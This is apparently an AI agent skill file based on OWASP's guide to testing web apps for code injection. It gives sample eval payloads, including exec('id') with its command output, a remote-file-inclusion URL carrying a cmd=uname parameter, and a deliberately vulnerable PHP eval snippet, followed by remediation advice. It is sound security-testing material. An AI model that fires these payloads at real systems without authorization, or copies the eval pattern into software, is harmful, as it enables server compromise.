---
name: code-injection
description: "Test whether input reaches a language evaluation function — eval, assert, preg_replace with /e, and similar PHP and scripting sinks — and chains into file inclusion. Use when a parameter appears to be interpreted rather than merely stored."
---

# Code Injection

> **[11 Injection](../SKILL.md)** · [Methodology](../../../references/methodology.md) · [Rules of engagement](../../../CLAUDE.md)

## Objective

- Identify injection points where you can inject code into the application.
- Assess the injection severity.

## References

- **WSTG (latest):** WSTG-INJT-05 — https://wstg.owasp.org/latest/11-Injection/05-Code_Injection/
- **WSTG 4.2:** WSTG-INPV-11 — Testing for Code Injection

## Technical Background

This section describes how a tester can check if it is possible to enter code as input on a web page and have it executed by the web server.

In [Code Injection](https://owasp.org/www-community/attacks/Code_Injection) testing, a tester submits input that is processed by the web server as dynamic code or as an included file. These tests can target any server-side language that can evaluate a string as code, such as PHP, Python, or JavaScript. Proper input validation and secure coding practices need to be employed to protect against these attacks.

## Manual Testing

### Black-Box Testing

#### Evaluated Input

Look for parameters whose values look like expressions, templates, filters, or calculations, and send a value that changes when it is evaluated. If the application returns the result of the expression instead of the text that was sent, the input is being run as code. A follow-up value that calls a function confirms it, and an incomplete expression often causes a parse error.

For example, a calculator page passes the `expr` parameter to PHP's `eval()`. Sending these values to `https://www.example.com/calc.php?expr=` (URL-encoded) gives the following responses:

|Value of `expr`|Response|
|---------------|--------|
|`7*6`|`Result: 42`|
|`phpversion()`|`Result: 8.3.6`|
|`exec('id')`|`Result: uid=33(www-data) gid=33(www-data) groups=33(www-data)`|
|`7*`|`500 Internal Server Error`|

The first value shows that the input is evaluated, the second confirms that it runs as PHP, and the third shows that code injection gives operating system command execution as the web server user.

#### PHP Injection Vulnerabilities

Using the querystring, the tester can inject code (in this example, a malicious URL) to be processed as part of the included file:

`https://www.example.com/uptime.php?pin=https://www.example2.com/packx1/cs.jpg?&cmd=uname%20-a`

> The malicious URL is accepted as a parameter for the PHP page, which will later use the value in an included file.

### Gray-Box Testing

#### Code Evaluation Functions

Examine the code for user input that reaches a function that runs a string as code:

- PHP: `eval()`, and in older versions `assert()` with a string argument (removed in PHP 8.0), `create_function()` (removed in PHP 8.0), and `preg_replace()` with the `/e` modifier (removed in PHP 7.0)
- Python: `eval()` and `exec()` (and `compile()`, which only produces a code object that `exec()` or `eval()` then runs, so compilation alone is not execution)
- JavaScript and Node.js: `eval()`, `new Function()`, `setTimeout()` and `setInterval()` with a string argument, and the `vm` module
- Ruby: `eval()`, `instance_eval()`, and `class_eval()`
- Java: `ScriptEngine.eval()` and expression language evaluators

The calculator in the previous example builds its code from the request:

```php
<?php
$expr = $_GET['expr'] ?? '0';
eval('$result = ' . $expr . ';');
echo "Result: " . $result . "\n";
```

Any PHP code in `expr` runs with the privileges of the web server. Input that only needs to be calculated or filtered should be handled by a parser that accepts a fixed set of operations, never by passing it to an evaluation function.

### References

- [Insecure.org](https://insecure.org/)
- [Wikipedia](https://www.wikipedia.org)
- [OWASP Community - Code Injection](https://community.owasp.org/attacks/Code_Injection)

> **Detailed sub-techniques** (kept in a reference file to keep this skill concise): see [references/code-injection-techniques.md](references/code-injection-techniques.md). Covers: File Inclusion.

## Remediation

- Do not evaluate user input. Remove `eval`, `assert`, `create_function`, `preg_replace` with `/e`, and dynamic `include`/`require` on user-controlled paths.
- Replace dynamic dispatch with an explicit map from an allowlisted key to a function.
- Where a dynamic include is unavoidable, resolve it against a fixed allowlist of filenames, not a path.
- Disable remote inclusion (`allow_url_include`, `allow_url_fopen`) and run with least privilege so execution has limited reach.

## Reporting

- **Suggested title:** Code Injection in `<endpoint / parameter>`
- **Severity:** Injection is typically High-Critical (OWASP Top 10 A03); scope by data and command reach.
- **Mappings:** WSTG-INJT-05 / WSTG 4.2 WSTG-INPV-11; add CWE and OWASP Top 10 where applicable.

## Further Reading

- WSTG page: https://wstg.owasp.org/latest/11-Injection/05-Code_Injection/
